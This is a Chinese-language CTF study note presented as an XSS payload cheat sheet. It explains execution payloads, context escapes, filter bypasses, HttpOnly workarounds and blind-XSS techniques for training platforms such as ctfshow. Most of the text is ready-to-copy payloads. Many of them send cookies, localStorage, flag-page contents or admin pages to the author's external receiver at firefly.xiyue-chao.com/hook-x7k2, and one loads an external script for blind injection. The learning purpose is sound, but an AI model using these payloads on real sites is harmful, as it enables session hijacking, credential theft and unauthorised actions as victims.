---
title: "XSS Payload 速查（每条带原理）"
published: 2026-12-01
description: "CTF Web-XSS 常用 payload 合集：执行验证、cookie 外带、上下文适配、过滤绕过、HttpOnly 与非 cookie 目标、盲打，每条附原理、适用场景与坑。"
tags: [XSS, Web安全, Payload, CTF, ctfshow]
category: "学习记录"
series: "Web笔记"
seriesOrder: 1
---

> 接收端（我自己的 Cloudflare Worker）：`//firefly.xiyue-chao.com/hook-x7k2`
> 参数约定：`c` = cookie、`u` = 来源 URL、`f` = 页面内容、`ls` = localStorage
> 全文不含 `encodeURIComponent`，理由见第 8 节。
> 仅用于自建靶场 / HelloCTF / ctfshow 等授权环境。

---

## 0. 先立三个概念（不然后面全是死记）

- **输入点（source）**：用户能控制的那段数据，比如 `?msg=`、搜索框、留言板、文件名。
- **输出点（sink）**：这段数据最终被写进页面的位置——HTML 正文、标签属性、JS 字符串、注释。
- **上下文（context）**：sink 的语法环境。**同一个 payload 在不同上下文里效果完全不同**，这是 XSS 最核心的思维。

判断顺序永远是：先打一个 `test123`，F12 看它在源码的哪个位置，再按第 3 节选写法。

---

## 1. 执行验证类：证明 payload 真的跑了

### 1.1 `<script>alert(1)</script>`

**原理**：HTML 解析器遇到 `<script>` 开始标签，把里面的内容交给 JS 引擎执行，不需要任何交互、不需要用户点击。

**坑**：如果这段 HTML 是通过 `innerHTML` 写进页面的，**`<script>` 不会执行**（HTML 规范规定 innerHTML 插入的 script 不运行）。这种情况必须换成 1.2 的事件型写法。

### 1.2 `<img src=x onerror=alert(1)>`

**原理**：`src=x` 是个不存在的地址，图片加载失败 → 触发 `onerror` 事件 → 执行后面那串 JS。图片加载是异步的，但失败回调几乎立刻到达。

**为什么它是万金油**：`innerHTML` 插入的标签**会执行事件属性**（不像 script 标签被拦），所以 DOM 型 XSS 里它是首选。

#### onerror 详解：它为什么必然触发

**1) 它是什么**
`onerror` 是 HTML 元素的**事件属性**（event handler attribute，DOM0 级绑定），语义是"这个元素加载资源失败时，执行引号里这段 JS"。对照组是 `onload`——资源**加载成功**才跑。一个管失败，一个管成功。

**2) `src=x` 为什么 100% 失败**
浏览器拿到 `<img src=x>` 的流程：

1. 把 `x` 当**相对 URL**，拼成 `https://当前域名/x`（页面有 `<base>` 时按 base 拼）；
2. 发起请求 → 文件不存在 → 返回 **404**；
3. 404 的响应不是图片数据 → **解码失败** → 触发 error 事件。

注意第 3 步：哪怕服务器真返回了内容，只要不是合法图片格式（或被 `Content-Type` 判成非图片并配合 `nosniff`），一样会触发 `onerror`。所以"失败"几乎是必然的，不依赖目标站有没有那个文件。

另外这两种情况也会触发：请求被 CSP 的 `img-src` 拦掉、网络层直接失败（DNS 错、连接被重置）。

**3) 为什么不需要用户交互**
图片加载是浏览器解析到标签后**自动发起**的，失败回调异步返回但通常在毫秒级。整个过程没有点击、没有鼠标经过，所以盲打/机器人访问场景下也必然执行。

**4) 为什么 DOM 型漏洞里它是首选**
这是最容易卡住的一点：

- 用 `innerHTML` 塞 `<script>alert(1)</script>` → **不执行**（规范禁止 innerHTML 插入的脚本运行）；
- 用 `innerHTML` 塞 `<img src=x onerror=alert(1)>` → **事件属性正常执行**。

因为事件属性是标签被解析成 DOM 节点后由浏览器事件系统调用的，不走"执行脚本"那条被限制的路径。

**5) `this.src='...?c='+document.cookie` 这半句在做什么**
- `this`：事件属性里指向**触发事件的那个元素**，也就是这张 img；
- `this.src = 新地址`：给图片换加载地址 → 浏览器再发一次 GET，目标就是接收端 `hook-x7k2?c=...`；
- 等于把"一次加载失败"改造成了"一次数据外带"。

**为什么不会死循环**：接收端固定返回 1×1 GIF + HTTP 200，第二次加载**成功** → `onerror` 不再触发 → 只发一次就停。
**反过来是坑**：接收端若返回 404 或超时，会不停重发，页面直接卡死。

**6) 细节与常见坑**

| 细节 | 说明 |
|---|---|
| 属性名大小写 | **不敏感**，`ONERROR=`、`OnErRoR=` 都认（引号里的 JS 区分大小写） |
| 值可省略引号 | `onerror=alert(1)` 可以，前提是值里没有空格 |
| 引号嵌套 | 外层属性用双引号、里面字符串用单引号，别混，混了会提前截断 |
| CSP | 站点有 `script-src` 且无 `unsafe-inline` 时事件属性被拦，Console 报 `Refused to execute inline event handler` |
| 关键字被过滤 | 换 `onload`（`<svg onload>`）、`onfocus`（`<input autofocus>`）、`ontoggle`（`<details open>`），原理都是"插入后必然触发某个事件" |

**7) 不只 img 有 onerror，“加载失败”这套逻辑通用**

```html
<script src=x onerror=alert(1)></script>
<link rel=stylesheet href=x onerror=alert(1)>
<video src=x onerror=alert(1)>
<audio src=x onerror=alert(1)>
<video><source src=x onerror=alert(1)></video>
```

`<img>` 进黑名单时，以上这些都是等价替补：**资源加载失败 → 触发 error → 执行属性里的代码**。

#### src 详解：这个属性到底在干什么

**1) src 是什么**
`src` 是 `source`（源）的缩写，是标签上的**属性**（attribute），作用是告诉浏览器"这个资源去哪里加载"。它和 `href` 的区别：`href` 是"链接到哪"，点了才去；`src` 是"嵌入什么"，浏览器**解析到标签就立刻去拉**，不等任何交互。

**2) 拆开这条 payload**

```html
<img src=x onerror="this.src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie">
└─┬─┘ └─┬─┘ └─┬─────────────────┬───────────────────────────┘
标签名  属性名   属性值                     事件处理代码
```

- `<img>`：标签名，决定这是个图片元素；
- `src=x`：属性名 + 属性值，让浏览器去加载相对地址 `x`；
- `onerror="..."`：事件属性，加载失败时执行引号里的 JS。

三部分缺一不可：没有 `src` 就没有"加载"这个动作，也就没有"失败"这个事件。

**3) 为什么 `src` 不能省**
浏览器解析到 `<img>` 时，会**立即**发起对 `src` 的请求——这是 XSS 里最关键的"自动性"：标签一出现就跑，不用用户点击、不用鼠标经过，盲打/机器人访问场景同样必然执行。

如果只写 `<img onerror=alert(1)>` 而不给 `src`，元素没有资源要加载，多数情况下不会产生 error 事件，payload 直接哑火。所以 `src` 是这套写法的"点火器"，**哪怕它的值毫无意义也必须写**。

**4) 为什么值要写成 `x` 这种不存在的东西**
`x` 没有协议、没有域名，浏览器按**相对 URL** 补全成 `https://当前域名/x`：文件不存在 → 404 → 返回内容不是图片 → **解码失败** → 触发 `onerror`。

重点是"**必须失败**"，具体值随便：`src=x`、`src=1`、`src=.`、`src=//0` 效果一样。反过来，如果 `src` 指向一张真能加载成功的图，只会触发 `onload`，`onerror` 不会跑。

**5) 完整时间线**

1. HTML 解析到 `<img src=x ...>`，立刻向 `/x` 发 GET；
2. 服务器 404（或返回一段不是图片的内容）；
3. 浏览器按图片解码失败 → 触发 `onerror`；
4. 执行属性里的 JS：`this.src='//hook?c='+document.cookie`；
5. 浏览器为新 `src` 再发一次 GET，cookie 就沿着 URL 带出去了。

第 4 步改的是**同一个元素的 `src`**，所以是"用一次加载失败，换一次数据外带"。

**6) 同名属性，不同标签含义不一样**

| 标签 | `src` 指向什么 | 会不会执行代码 |
|---|---|---|
| `<script src=...>` | 外部 JS 文件 | **会执行** |
| `<img src=...>` | 图片 | 不会，只能借 `onerror` 借道 |
| `<iframe src=...>` | 嵌套页面 | 页面里的脚本会跑 |
| `<video>/<audio> src=...` | 音视频 | 不会，靠 `onerror` |
| `<input type=image src=...>` | 按钮图片 | 不会，靠 `onerror` |

这张表解释了一个常见误解：`<img>` 的 `src` 本身**不执行代码**，它只负责"失败"；真正干活的是 `onerror` 里那串 JS。这也是 web317 过滤 `<script>` 却打不死这套写法的原因——根本没用 script 标签。

**7) 常见坑**

| 坑 | 说明 |
|---|---|
| `src=""` 空值 | 部分浏览器不发请求，可能不触发 `onerror`，别用空值 |
| `src` 能加载成功 | 只会触发 `onload`，`onerror` 不跑 |
| 接收端返回 404 | 第 4 步换的新 `src` 也失败 → 再次触发 `onerror` → 死循环，页面卡死；接收端必须返回一张真图（1×1 GIF + 200） |
| 只写 `onerror` 不写 `src` | 依赖浏览器对"无 src 的 img"的实现差异，不可靠，别赌 |
| CSP `img-src` 限制 | 外带域名不在白名单时请求被拦，`this.src` 那步发不出去 |

**8) 一句话记法**
`src` = 让浏览器去拉一个**注定失败**的东西；`onerror` = 失败后领到的**执行机会**。


### 1.3 `<svg onload=alert(1)>`

**原理**：SVG 在 HTML 里是独立的 XML 子文档，插入 DOM 后会触发一次 `load` 事件，和图片能不能加载无关。

**优势**：不依赖任何"加载失败"，被插入即执行；而且 `<svg>` 常常不在过滤黑名单里。

#### svg onload 详解：怎么构造，为什么它比 img onerror 更稳

**1) 最简形态**

```html
<svg onload=alert(1)>
```

加闭合更保险（有些回显位置不加闭合会被后面的内容吞掉）：

```html
<svg onload=alert(1)></svg>
```

**2) 和 img onerror 的本质区别**

| 对比项 | `<img src=x onerror=...>` | `<svg onload=...>` |
|---|---|---|
| 依赖条件 | 资源**加载失败** | 元素**解析完成** |
| 是否发网络请求 | 会（请求 `/x` → 404） | 不发，纯本地解析 |
| 触发的事件 | `error` | `load` |
| 断网/目录不存在时 | 仍可（请求失败也算失败） | 完全不受影响 |
| 被过滤的常见原因 | `img` 关键字 | `svg` 关键字 |

`load` 事件的语义是“资源准备好了”。对 `<img>` 指图片下载成功；对 inline `<svg>` 指**这段 SVG 子树解析完成、建立好渲染树**——所以它根本不看网络，插入即触发。

> 名词：inline SVG = 直接写在 HTML 里的 `<svg>...</svg>`，不是外部 `.svg` 文件。它在 HTML 解析器里是“外来内容”（foreign content），会按 XML 规则单独建一棵子树。

**3) 构造四步**

第 1 步看回显位置，决定要不要先闭合当前上下文：

| 回显位置 | 写法 |
|---|---|
| 纯文本节点（`<div>你的输入</div>`） | 直接 `<svg onload=alert(1)>` |
| HTML 属性值里（`<input value="你的输入">`） | 先闭合：`"><svg onload=alert(1)>` |
| `<script>` 标签内部 | 插不了标签，只能写 JS 语句，换路子 |
| `<textarea>` / `<title>` 等文本容器内 | 先闭合：`</textarea><svg onload=alert(1)>` |
| 已在一个标签中间（`<p>你的输入</p>`） | 直接插，或用 `</p><svg ...>` 断句 |

第 2 步选事件：默认 `onload`；被拦就换 `onbegin`（见下文变形）。

第 3 步写动作：先 `alert(1)` 验证，确认执行后再换外带。

第 4 步按过滤变形。

**4) 成品清单（可直接抄）**

```html
<!-- 基础验证 -->
<svg onload=alert(1)>
<svg onload=alert(document.domain)>
<svg onload=alert(1)></svg>

<!-- 空格被过滤：用 / 当属性分隔符 -->
<svg/onload=alert(1)>

<!-- 盲打外带：只发请求，不跳页面 -->
<svg onload="new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie">

<!-- 顺带带上来路，方便排查 -->
<svg onload="new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie+'&u='+encodeURIComponent(location.href)">

<!-- onload 被关键字过滤：换 SMIL 事件 -->
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
<svg><set onbegin=alert(1) attributeName=x to=y>
```

外带为什么用 `new Image()` 而不是 `location.href`：`location.href` 会把页面跳走，bot 立刻离开目标站，后续利用（同源 fetch、改密码等）全部中断；`new Image()` 只发一个 GET，页面原地不动。

**5) 过滤变形对照**

| 被拦的东西 | 换法 |
|---|---|
| 空格 | `<svg/onload=alert(1)>`、`<svg%09onload=...>`、`<svg%0aonload=...>` |
| `svg` 关键字 | 退回 `<img src=x onerror=...>`（若 img 可用）、`<body onload=...>`、`<input autofocus onfocus=...>`、`<details open ontoggle=...>` |
| `onload` 关键字 | `<svg><animate onbegin=...>`、`<svg><set onbegin=...>` |
| `alert` | `confirm(1)`、`prompt(1)`、`console.log(1)`、直接外带 |
| 引号 | 值里无空格时可省引号：`onload=alert(1)` |

**6) 常见坑**

| 坑 | 说明 |
|---|---|
| 值里有空格却不加引号 | `onload=new Image()...` 会被截断，必须 `onload="..."` |
| 引号嵌套混用 | 外层双引号、里面字符串用单引号，混了会提前结束属性 |
| 想用 `<svg><script>` | 靠解析阶段执行；通过 `innerHTML` 插入时同样被规范挡掉，不稳 |
| CSP 限制 | `script-src` 无 `unsafe-inline` 时事件属性被拦，Console 报 `Refused to execute inline event handler` |
| 事件属性里写 `return false` | 当语句执行，没意义；直接写动作即可 |
| svg 未闭合 + 后面有其它标签 | 可能把后续内容吃进 svg 子树，建议补 `</svg>` |

**7) 一句话记法**
`img onerror` 靠“失败”换执行；`svg onload` 靠“建成”换执行——后者不拉任何资源，所以更稳，也是 web318（过滤 img）的标准替补。


### 1.4 `<body onload=alert(1)>`

**原理**：靠 body 的 `onload`。只有在整段 HTML 被重新解析（比如 `document.write`、或者直接替换整个文档）时才可靠。

**坑**：单纯在已有页面里插一个 `<body>` 标签，浏览器不会重建文档，`onload` 不一定触发。

### 1.5 `<input autofocus onfocus=alert(1)>`

**原理**：`autofocus` 让浏览器在元素插入后自动给它焦点 → 触发 `focus` 事件 → 执行。

**优势**：不需要用户操作，也不需要图片/媒体加载失败；在 `<script>` 和 `img` 都被过滤时很好用。

### 1.6 `<details open ontoggle=alert(1)>`

**原理**：`open` 属性从无到有会触发 `toggle` 事件，插入即触发一次。

**优势**：语义标签，很多 WAF 不认识它。

### 1.7 `<video><source onerror=alert(1)>`

**原理**：`<source>` 的地址无效 → 媒体加载失败 → `onerror`。

**用法**：`<img>` 被拦、但 `<video>` 没被拦时的替补。

### 1.8 `<a href="javascript:alert(1)">x</a>`

**原理**：`javascript:` 是伪协议，点击时浏览器把冒号后面的内容当脚本在当前页面上下文里执行。

**坑**：**必须点击**才会跑。盲打/机器人自动访问的场景下基本没用，只能做人工验证。

### 1.9 `<iframe src="javascript:alert(1)">`

**原理**：iframe 去导航到 `javascript:` URL，等于在子框架里执行脚本。

**坑**：现代浏览器对 iframe 的 `javascript:` 导航限制越来越严，Chromium 系常常拦截，只当备用。

### 1.10 `<object data="javascript:alert(1)">` / `<embed src="javascript:alert(1)">`

**原理**：同样是"子文档导航到 javascript: URL"的老路子，属于上古 payload，新浏览器多数已失效。列在这里只为了认识它，不要指望。

---

## 2. cookie 外带类：把数据送回自己的接收端

### 2.1 `<script>new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie</script>`

**原理**：
1. `new Image()` 创建一个游离的图片对象（不在页面上显示）；
2. 给它的 `src` 赋一个 URL，浏览器就发起一次 GET 请求；
3. **图片请求不受同源策略约束**，可以指向任意域名，所以能把数据带到自己的服务器；
4. `+document.cookie` 是字符串拼接，把 cookie 内容接在 `?c=` 后面一起发走。

**为什么用它而不是 fetch**：image 请求不发预检、不写 CORS、不会因为跨域失败，兼容性最好，也不会改动当前页面。

### 2.2 `<img src=x onerror="this.src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie">`

**原理**：`this` 指当前这个 `<img>` 元素，`this.src=...` 就是让这张图改去加载接收端地址，等于借它发一次请求。（`onerror` 本身为什么必然触发、`this` 指向谁，见 1.2 的「onerror 详解」）

**为什么不会死循环**：接收端固定返回一张 1×1 GIF（HTTP 200），第二次加载成功 → `onerror` 不再触发。

### 2.3 `<script>fetch('//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie)</script>`

**原理**：`fetch` 发 GET 请求。跨域时响应是 opaque（读不到内容），但**请求本身照样发出去**——对"外带数据"这个目的足够了。

**适用**：`<script>` 能写、图片请求反而被某种规则拦的场合。

### 2.4 `<script>location='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie</script>`

**原理**：直接把当前页面导航到接收端，cookie 在 URL 里。

**坑**：页面会跳走。盲打里管理员会话会被打断，后续动作做不了，一般不推荐；只在"一次触发、拿完就跑"的题里用。

### 2.5 `<script>new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie+'&u='+location.href</script>`

**原理**：两个参数用 `&` 拼接。`location.href` 是当前完整 URL，能告诉你**是哪道题、哪个页面打出来的**。

**为什么有用**：盲打时一次会收到很多条，`u` 是唯一的溯源线索。

### 2.6 `<script>new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie+'&ls='+JSON.stringify(localStorage)</script>`

**原理**：`JSON.stringify` 把 `localStorage` 这个对象序列化成字符串，再拼进 URL。很多站点把 token 存在 localStorage 而不是 cookie。

---

## 3. 按回显位置选写法（上下文适配）

| 回显落点 | payload | 原理 |
|---|---|---|
| HTML 正文 | `<script>alert(1)</script>` | 直接当新标签被解析 |
| 双引号属性内 | `"><script>alert(1)</script>` | `"` 先把属性值提前闭合，后面的 `<script>` 才能成为独立标签 |
| 单引号属性内 | `'><script>alert(1)</script>` | 同上，用单引号闭合 |
| 无引号属性内 | `x onmouseover=alert(1)` | 空格把当前属性断开，后面的 `onmouseover=` 被当成新属性 |
| JS 字符串里 | `';alert(1);//` | `'` 闭合字符串，`;` 结束语句，`//` 注释掉残留的尾巴 |
| JS 模板/JSON 里 | `</script><script>alert(1)</script>` | `</script>` 强制结束脚本块，再开一段新的 |
| `<textarea>` / `<title>` 内 | `</textarea><script>alert(1)</script>` | 这两个是 raw text 元素，内容不会被当标签解析，必须先显式闭合 |

**关键理解**：转义的永远是"该上下文里有特殊含义的字符"。属性里要的是引号，字符串里要的是引号+注释符，不是无脑 `<script>`。

---

## 4. 过滤绕过：被拦了怎么办

### 4.1 空格被过滤 → 用 `/` 当分隔符

```html
<img/src=x/onerror=alert(1)>
<svg/onload=alert(1)>
```

**原理**：HTML 解析器在标签内部把 `/` 也当分隔符（原本是自闭合标记），所以 `<img/src=x` 等价于 `<img src=x`。

### 4.2 关键字被过滤 → 大小写混搭

```html
<ScRiPt>alert(1)</sCrIpT>
```

**原理**：HTML 标签名**大小写不敏感**，而按字符串匹配过滤的规则大多区分大小写。

### 4.3 `alert` / `document.cookie` 被过滤 → 字符串拼接

```html
<script>window['al'+'ert'](1)</script>
<script>self['docu'+'ment']['coo'+'kie']</script>
```

**原理**：拆开后每个片段都不构成敏感词，运行时才拼回完整属性名，属性访问用 `[]` 写法也可以。

### 4.4 括号被过滤 → 反引号

```html
<script>alert`1`</script>
```

**原理**：反引号是"标签模板"语法，`alert\`1\`` 等价于用数组参数调用 `alert`，不需要圆括号。

### 4.5 引号被过滤 → 字符码

```html
<script>alert(String.fromCharCode(49))</script>
```

**原理**：`fromCharCode(49)` 生成 `"1"`，全程不出现引号字面量。

### 4.6 `<script>` 整体被过滤 → 事件型标签全家桶

```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
```

**原理**：见第 1 节，都是"插入即触发"的事件，不依赖 script 标签。

### 4.7 `<>` 被过滤（无法新建标签）→ 复用已有元素

```html
x onmouseover=alert(1)
```

**原理**：如果输入点正好落在一个已有标签的属性区，不需要尖括号也能加事件属性，只是需要鼠标划过才触发。

### 4.8 数字被过滤

```html
<script>alert(1*1)</script>
```

**原理**：`1*1` 是表达式，运行时算出 1，字面上不含数字 ... 字面上还是有 1，这个只能算半吊子绕过；真正稳的是 `alert(length)` 这类用现成值。

---

## 5. HttpOnly / 非 cookie 目标

`document.cookie` 读不到 HttpOnly 的条目，这时候换目标：

### 5.1 读同源页面内容（flag 常藏在接口里）

```html
<script>fetch('/flag.php').then(r=>r.text()).then(t=>{new Image().src='//firefly.xiyue-chao.com/hook-x7k2?f='+t})</script>
```

**原理**：`fetch` 是**同源**请求（`/flag.php` 与当前页面同域），响应可以被读取；`then` 链把它转成文本再外带。

**坑**：`t` 里如果有 `&`、`#` 会截断 URL，这时候只能靠第 8 节说的服务端还原，或者改用 POST。

### 5.2 读 localStorage / sessionStorage

```html
<script>new Image().src='//firefly.xiyue-chao.com/hook-x7k2?ls='+JSON.stringify(localStorage)</script>
```

**原理**：存储接口不受 HttpOnly 限制，脚本能全量读取。

### 5.3 抓 CSRF token 再打后台

```html
<script>fetch('/admin.php').then(r=>r.text()).then(t=>{new Image().src='//firefly.xiyue-chao.com/hook-x7k2?p='+t.slice(0,3000)})</script>
```

**原理**：XSS 的最大价值不是"弹窗"，是**替受害者发同源请求**（它带着受害者的 cookie，自动通过鉴权），所以读页面、读接口远比偷 cookie 稳。

### 5.4 跨一层拿父窗口 cookie

```html
<script>new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+top.document.cookie</script>
```

**原理**：同源 iframe 里 `top` 指向最外层窗口，可以读它的 `document.cookie`；适合 XSS 点位于子框架的场景。

---

## 6. 盲打（看不到回显）

**定义**：注入点在后端/管理后台，你打完当场看不到效果，只能等机器人来访问。

### 6.1 直接内联

```html
<script>new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie+'&u='+location.href</script>
```

**原理**：不依赖任何回显，只要机器人打开了被注入的页面，请求就会发到你的接收端。

### 6.2 外部 JS（多处复用）

```html
<script src="https://你的 gist raw 地址/x.js"></script>
```

```js
// x.js 内容
new Image().src='//firefly.xiyue-chao.com/hook-x7k2?c='+document.cookie+'&u='+location.href;
```

**原理**：payload 只有一行引用，长度极短，适合有长度限制的注入点；逻辑集中在一个文件里，改一次全生效。

**坑**：`hook-x7k2` **不能**当 js 地址用——它返回 `Content-Type: image/gif`，浏览器会拒绝把它当脚本执行。js 必须放在真能返回 `text/javascript` 的地方。

### 6.3 触发链（让机器人来）

**原理**：盲打的两段是分开的——(1) 把 payload 存进后端，等管理员查看时触发；(2) 管理员那个浏览器带着**管理员身份的 cookie** 发请求到你的接收端。所以"存进去"和"等它来"都要做，缺一半就没数据。

---

## 7. 收到一堆空记录 / 打不通时的排查顺序

1. **先看有没有执行**：`alert(1)` 不弹 → payload 没跑，不是接收端的问题。
2. **看源码有没有被转义**：`<` 变成 `&lt;` → 服务端做了 HTML 实体编码，得换上下文或找别的输入点。
3. **看 Console 有没有 CSP 报错**：`Refused to execute inline script` 说明站点有 CSP，`<script>` 和事件属性都会被挡，基本只能找服务端解析型漏洞。
4. **看 cookie 是不是空的**：`c=` 后面空 → HttpOnly，换第 5 节的目标。
5. **看是否混合内容**：https 靶场 + http 接收端会被浏览器直接拦掉，接收端必须 https（你的 Worker 默认就是）。
6. **看长度**：有些输入点限 30/50 字符，超了会被截断，payload 断在半截（你之前那两条 `c=' encodeURIComponent(document.cookie` 就是这么废的）。
7. **看记录里的 `u`**：确认是不是你要的那道题触发的，别把扫描器的请求当成果。

---

## 8. 为什么可以不带 `encodeURIComponent`

- URL 的查询串**只按 `&` 切分参数**，`;` 不会切，所以 `a=1; b=2` 这种 cookie 能整条落进 `c`；
- 空格在赋值给 `src` 时会被浏览器自动转成 `%20`；
- 真正会失真的只有四个字符：

| 字符 | 后果 |
|---|---|
| `&` | 被当参数分隔符，后半截变成另一个键（数据没丢，`params` 里多出键） |
| `#` | 之后内容被当锚点，服务端一个字节都收不到 |
| `+` | 到达服务端时被解成空格（base64 里的 `+` 高频踩） |
| `%` | 可能被当编码前缀，解出乱码 |

- 我的 Worker 里对参数做了一次 `safeDecode`（带 try/catch），所以面板显示的是原文；如果值里本来就带 `%`，解码失败会原样保留，不会 500。

**结论**：日常 CTF 不需要编码；只有目标 cookie 明确是 base64（含 `+`）时才需要特殊处理。
---

## 9. 外带写法对比与触发时机（补充）

> 打完 ctfshow 319 之后补的一节：外带的目的都一样，写法选错就是收不到数据。

### 9.1 六种外带写法，什么时候用哪种

| 写法 | 请求 | 是否跳页 | 受 CORS 影响 | 长度 | 适用场景 |
|---|---|---|---|---|---|
| `new Image().src=u` | GET | 否 | 否 | 短 | **默认首选**，图片请求不受同源策略限制 |
| `this.src=u` | GET | 否 | 否 | 最短 | **只能写在 img 上**，见 9.2 |
| `location=u` | GET | **是** | 否 | 最短 | 只发一次、不在乎后续；页面会跳走 |
| `fetch(u)` | GET/POST | 否 | 跨域响应读不到，但请求照发 | 中 | 需要 POST 或带 body |
| `new XMLHttpRequest()` | GET/POST | 否 | 同上 | 长 | 老浏览器兜底 |
| `navigator.sendBeacon(u,d)` | POST | 否 | 否 | 中 | 页面马上要关闭、数据量较大 |

**fetch 的坑**：跨域时不加 `mode:'no-cors'`，浏览器先发 OPTIONS 预检，很多接收端不回预检，真正请求就发不出去。写 `fetch(u,{mode:'no-cors'})` 最稳。

**sendBeacon 的价值**：专门为「页面即将卸载」设计，`beforeunload` 阶段比 img 更可靠，适合拿大段内容。

### 9.2 `this.src` 只能写在 img 上（最容易踩的坑）

| 场景 | `this` 指向 | `this.src='//hook?c='+document.cookie` 会不会发请求 |
|---|---|---|
| `<img src=x onerror="...">` | img 元素 | ✅ 会，赋值即重新加载 |
| `<input autofocus onfocus="...">` | input 元素 | ❌ **不会** |
| `<body onload="...">` | body 元素 | ❌ 不会 |
| `<a onmouseover="...">` | a 元素 | ❌ 不会，改属性不导航 |

**原因**：`src` 是 `img` 的**内容属性**，浏览器看到它变化就去加载资源；`input`、`body` 没有 `src` 内容属性，`this.src=...` 只是给对象挂了个普通 JS 属性，不产生任何网络行为。

所以从 img 抄来的 `this.src` 挪到 `onfocus` 里必然失效，必须换成 `new Image().src=...`。

### 9.3 无头浏览器里只认这四种触发方式

| 事件 | 元素 | 触发条件 | 需要交互吗 |
|---|---|---|---|
| `onerror` | img / script / video source | 资源**加载失败** | 否 |
| `onload` | svg / body / iframe | 资源**加载成功** | 否 |
| `onfocus` + `autofocus` | input / textarea / select | 自动获得焦点 | **否，同步触发** |
| `onanimationstart` | 任意元素 + CSS 动画 | 动画开始 | 否 |
| `ontoggle` | details | 带 `open` 属性 | 否 |
| `onmouseover` / `onclick` | 任意 | 鼠标移入 / 点击 | 是，盲打基本打不通 |

`autofocus onfocus` 是这里最稳的一个：页面解析到元素就立刻执行，**不等网络、不等用户**。

### 9.4 img 打不通：先分清「被过滤」还是「没等到」

同样是 `<img src=x onerror=...>`，失败有两种完全不同的原因，排查方向相反：

**原因一：标签或事件被黑名单拦**

```
preg_match('/script|img|onerror|onload|svg/i', $msg)
```

判断方法：把 payload 提交上去，看**返回的 HTML 里** `<img` 和 `onerror` 还在不在。被删或被替换成 `&#61;` 之类，就是过滤，换标签（input / svg / details）。

**原因二：时序赶不上**

| 写法 | 触发速度 |
|---|---|
| `<img src=1 onerror=...>` | 同域相对路径，立刻 404，秒触发 |
| `<img src="//慢域名/x" onerror=...>` | 要 DNS + 建连，超时可能好几秒 |

bot 打开页面往往几秒内就关了，图还没「失败」，onerror 根本不执行。**验证办法：把 src 换成 `1` 再打一次**，能收到就是时序问题，不是过滤。

### 9.5 案例：319 为什么 img 不行、input 可以

- 输出点在 HTML 正文里（`<div>` 内部），不是属性，所以不存在闭合引号的问题。
- img 方案失败只有两种可能：`img` / `onerror` 被黑名单拦，或者 `src` 指向外域、超时前 bot 已关页面。
- `input autofocus onfocus` 成功，是因为它同时绕开了两件事：**不依赖网络加载**、**不依赖用户交互**，解析即执行。
- 顺带一提：这个场景下 `this.src` 写法无效（见 9.2），必须用 `new Image().src`。

**排查顺序**：先看返回 HTML 有没有被过滤 → 再换 `src=1` 测时序 → 最后看响应头 `Content-Security-Policy` 有没有 `img-src` 限制。
---

## 10. 事件（Event）整理表

> 一句话原则：盲打时 bot 打开页面几秒就走，**只有「零交互事件」值得赌**，剩下的全看运气。9.3 那四行是这里的一个子集。

### 10.1 零交互：payload 一渲染就执行

| 事件 | 挂在什么标签 | 触发条件 | 依赖 | 备注 |
|---|---|---|---|---|
| `onerror` | img / script / input type=image / audio / video / source | 资源加载**失败** | 一次失败请求 | `src=x` 同域 404 最快；`src` 指外域可能超时 |
| `onload` | svg / iframe / body / img / video | 资源加载**成功**或解析完成 | 一次请求或解析 | `<svg onload=...>` 解析即触发，最经典 |
| `onfocus` + `autofocus` | input / textarea / select | 元素自动获得焦点 | 无 | **同步执行**，不等网络、不等用户，319 靠它 |
| `onanimationstart` | 任意元素 + CSS 动画 | `@keyframes` 动画开始 | 页面里有对应 CSS | 专治只黑 `onerror`/`onload` 的过滤 |
| `ontoggle` | details | `open` 状态改变 | 标签带 `open` | `<details open ontoggle=...>` |
| `onbegin` | SVG 的 animate / set | SMIL 动画开始 | 无 | Chrome 支持，冷门好用 |
| `onstart` | marquee | 开始滚动 | 无 | 老标签，新浏览器兼容性不稳 |
| `onbeforematch` | 带 `hidden="until-found"` 的元素 | 页内查找命中 | 基本不会触发 | 知道有这回事就行 |
| `oncontentvisibilityautostatechange` | 带 `content-visibility:auto` 的元素 | 进入渲染范围 | Chrome 111+ | 太新，靶场少 |
| `onscrollend` | 滚动容器 | 滚动结束 | 需要滚动 | 新特性，同上 |

两个能直接抄的例子：

```
<style>@keyframes x{}</style><img style="animation:x 1s" onanimationstart="new Image().src='//hook?c='+document.cookie">
```

```
<details open ontoggle="new Image().src='//hook?c='+document.cookie">
```

### 10.2 半自动：要页面自己发生点变化

| 事件 | 触发条件 | 实战可用性 |
|---|---|---|
| `onhashchange` | URL 的 `#` 部分变化 | 低，bot 不会去改 hash |
| `onpopstate` | 前进/后退 | 低 |
| `onpageshow` | 页面显示（含 BFCache 恢复） | 中，写在 body 上偶尔能抢到首次显示 |
| `onresize` | 窗口尺寸变化 | 低，bot 窗口尺寸固定 |
| `onscroll` | 发生滚动 | 低，除非页面自己滚 |
| `onstorage` | 同一源另一标签页改了 localStorage | 极低 |
| `onmessage` | 收到 postMessage | 需要配合发送方 |
| `ontransitionend` | CSS 过渡真的跑完 | 中，需要先有属性变化 |
| `onloadedmetadata` / `oncanplay` | 音视频元数据就绪 | 中，依赖资源能加载 |

### 10.3 需要人动手：盲打基本无效

| 事件 | 需要什么 |
|---|---|
| `onclick` / `onmousedown` / `onpointerdown` | 点一下 |
| `onmouseover` / `onmouseenter` / `onpointerover` / `onmousemove` | 鼠标划过来 |
| `onkeydown` / `onkeyup` / `onkeypress` | 敲键盘 |
| `oninput` / `onchange` | 在输入框里改内容 |
| `onsubmit` / `onreset` | 提交 / 重置表单 |
| `oncontextmenu` | 右键 |
| `oncopy` / `oncut` / `onpaste` | 复制剪切粘贴 |
| `ondragstart` / `ondrop` | 拖拽 |
